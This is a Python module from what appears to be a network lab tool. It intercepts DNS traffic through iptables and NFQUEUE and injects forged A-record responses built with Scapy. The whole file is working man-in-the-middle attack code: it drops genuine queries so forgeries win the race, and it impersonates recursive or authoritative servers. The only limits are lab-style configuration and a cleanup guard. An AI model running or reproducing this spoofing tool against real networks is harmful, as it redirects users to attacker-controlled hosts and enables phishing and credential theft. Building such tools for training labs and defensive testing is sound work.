"""DNS module: NFQUEUE interception and forged response injection.

The module installs a ``FORWARD``-chain iptables rule that routes UDP/53
traffic through an NFQUEUE.  A daemon thread inspects each queued packet
with Scapy:

* Queries whose name matches an entry in ``config.domains`` are answered
  with a forged A-record carrying the configured IP, and the original
  query is dropped so a genuine upstream reply cannot race the forgery.
* All other queries are accepted (forwarded) so the upstream resolver
  handles them transparently.

iptables rules and ``ip_forward`` are managed by
:class:`nettool.network.system.SystemStateGuard`, so ``cleanup()``
restores the host to its pre-run state even on crash.

For the ``dns-recursive`` cache testing scenario: because matching queries
are dropped before they ever reach the resolver, the resolver's cache is
not populated by the client path.  Use the ARP module to position the tool
as MITM, then ``rndc dumpdb -cache`` on ``dns-recursive`` to observe the
effect of any manually injected packets.

The forged response's ``aa`` bit depends on the role selected via
``--dns-spoof-role``: ``client`` impersonates the recursive resolver
(``aa=0``) and ``resolver`` impersonates an authoritative server
(``aa=1``). Only the impersonated identity changes; the interception
logic is identical for both paths.
"""

from __future__ import annotations

import logging
import threading
from typing import Any

from nettool.config import DnsSpoofRole, LabToolConfig
from nettool.modules.base import BaseModule
from nettool.network.discovery import NetworkContext
from nettool.network.system import SystemStateGuard

logger = logging.getLogger("nettool.modules.dns")

DNS_PORT = 53
DEFAULT_QUEUE_NUM = 0
DEFAULT_TTL = 60


def _load_scapy() -> Any:
    """Import Scapy lazily so config/CLI tests can run without Scapy installed."""
    try:
        import scapy.all as scapy  # type: ignore[import-untyped]
    except ImportError as exc:
        raise RuntimeError(
            "Scapy is required for the DNS module. "
            "Install dependencies or run inside tool-node."
        ) from exc
    return scapy


def _load_netfilterqueue() -> Any:
    """Import NetfilterQueue lazily so unit tests can run without libnetfilter_queue."""
    try:
        import netfilterqueue  # type: ignore[import-untyped]
    except ImportError as exc:
        raise RuntimeError(
            "NetfilterQueue is required for the DNS module. "
            "Install dependencies or run inside tool-node."
        ) from exc
    return netfilterqueue


def _qname_to_str(qname: str | bytes) -> str:
    if isinstance(qname, bytes):
        return qname.decode("ascii", errors="ignore")
    return str(qname)


class DomainMapper:
    """Case-insensitive, trailing-dot-tolerant ``domain -> IP`` lookup table.

    Query names on the wire are bytes ending with a root dot (``b'shop.lab.'``),
    while CLI mappings come from ``--domain shop.lab=10.10.0.66``.  This class
    normalises both sides so matches are reliable.
    """

    def __init__(self, mappings: dict[str, str]) -> None:
        self._mappings: dict[str, str] = {}
        for domain, ip in mappings.items():
            key = self._normalize(domain)
            if not key or not ip:
                continue
            self._mappings[key] = ip.strip()

    @staticmethod
    def _normalize(name: str) -> str:
        return name.strip().rstrip(".").lower()

    def lookup(self, qname: str | bytes) -> str | None:
        if isinstance(qname, bytes):
            qname = qname.decode("ascii", errors="ignore")
        return self._mappings.get(self._normalize(qname))

    def __len__(self) -> int:
        return len(self._mappings)


class DnsModule(BaseModule):
    """Intercepts UDP/53 queries and forges responses for configured domains."""

    name = "dns"

    def __init__(
        self,
        config: LabToolConfig,
        context: NetworkContext | None = None,
        *,
        queue_num: int = DEFAULT_QUEUE_NUM,
    ) -> None:
        super().__init__(config, context)
        self._queue_num = queue_num
        self._mapper = DomainMapper(config.domains)
        self._scapy: Any | None = None
        self._nfqueue: Any | None = None
        self._worker_thread: threading.Thread | None = None
        self._stop_event = threading.Event()
        self._guard: SystemStateGuard | None = None

    # ----- lifecycle -----------------------------------------------------

    def setup(self) -> None:
        if not self._mapper:
            logger.warning(
                "DNS module started with no domain mappings; "
                "all queries will be forwarded transparently."
            )
        self._scapy = _load_scapy()
        self._guard = SystemStateGuard(
            proxy_port=self.config.proxy_port,
            enable_dns_nfqueue=True,
            enable_http_redirect=False,
            queue_num=self._queue_num,
        )
        self._guard.__enter__()
        logger.info(
            "DNS interception installed on NFQUEUE %d (%d mapping(s)).",
            self._queue_num,
            len(self._mapper),
        )

    def start(self) -> None:
        nfqueue = _load_netfilterqueue()
        self._stop_event.clear()
        queue = nfqueue.NetfilterQueue()
        queue.bind(self._queue_num, self._process_packet)
        self._nfqueue = queue
        self._worker_thread = threading.Thread(
            target=self._run_loop,
            args=(queue,),
            name="dns-nfqueue",
            daemon=True,
        )
        self._worker_thread.start()
        logger.info(
            "DNS worker running on interface %s.",
            self.context.interface if self.context else "auto",
        )

    def stop(self) -> None:
        self._stop_event.set()
        if self._nfqueue is not None:
            try:
                self._nfqueue.unbind()
            except Exception:  # noqa: BLE001
                pass

            self._nfqueue = None
        if self._worker_thread is not None:
            self._worker_thread.join(timeout=2.0)
            self._worker_thread = None
        logger.info("DNS worker stopped.")

    def cleanup(self) -> None:
        if self._guard is not None:
            try:
                self._guard.__exit__(None, None, None)
            finally:
                self._guard = None
        logger.info("DNS interception removed.")

    # ----- worker loop ---------------------------------------------------

    def _run_loop(self, queue: Any) -> None:
        try:
            queue.run()
        except Exception as exc:  # noqa: BLE001
            if not self._stop_event.is_set():
                logger.error("NFQUEUE loop terminated unexpectedly: %s", exc)

    def _process_packet(self, packet: Any) -> None:
        try:
            self._handle_packet(packet)
        except Exception as exc:  # noqa: BLE001
            logger.debug("Malformed packet accepted: %s", exc)
            try:
                packet.accept()
            except Exception:  # noqa: BLE001
                pass

    def _handle_packet(self, packet: Any) -> None:
        assert self._scapy is not None
        scapy = self._scapy

        ip = scapy.IP(packet.get_payload())
        if not (ip.haslayer(scapy.UDP) and ip.haslayer(scapy.DNS)):
            packet.accept()
            return

        udp = ip[scapy.UDP]
        dns = ip[scapy.DNS]

        # Only outbound queries destined for port 53.
        if udp.dport != DNS_PORT or dns.qr != 0:
            packet.accept()
            return

        # question section
        qd = dns.qd
        if isinstance(qd, list):
            qd = qd[0] if qd else None
        if qd is None:
            packet.accept()
            return

        target_ip = self._mapper.lookup(qd.qname)
        if target_ip is None:
            packet.accept()
            return

        logger.info("DNS spoof: %s -> %s", _qname_to_str(qd.qname), target_ip)
        response = self._build_response(ip, dns, target_ip)
        self._send_response(response)
        packet.drop()

    # ----- response construction ----------------------------------------

    def _build_response(self, ip: Any, dns: Any, target_ip: str) -> Any:
        """Build a forged DNS response for a matching query."""
        assert self._scapy is not None
        scapy = self._scapy

        qd = dns.qd
        if isinstance(qd, list):
            qd = qd[0]

        if self.config.dns_spoof_role is DnsSpoofRole.RESOLVER:
            aa = 1
        else:
            aa = 0

        response = (
            scapy.IP(src=ip.dst, dst=ip.src)
            / scapy.UDP(sport=DNS_PORT, dport=ip[scapy.UDP].sport)
            / scapy.DNS(
                id=dns.id,
                qr=1,
                aa=aa,
                rd=dns.rd,
                ra=1,
                qdcount=1,
                ancount=1,
                qd=scapy.DNSQR(qname=qd.qname, qtype=qd.qtype, qclass=qd.qclass),
                an=scapy.DNSRR(
                    rrname=qd.qname,
                    type="A",
                    ttl=DEFAULT_TTL,
                    rdata=target_ip,
                ),
            )
        )
        return response

    def _send_response(self, response: Any) -> None:
        assert self._scapy is not None
        iface = self.context.interface if self.context else None
        self._scapy.send(response, iface=iface, verbose=False)
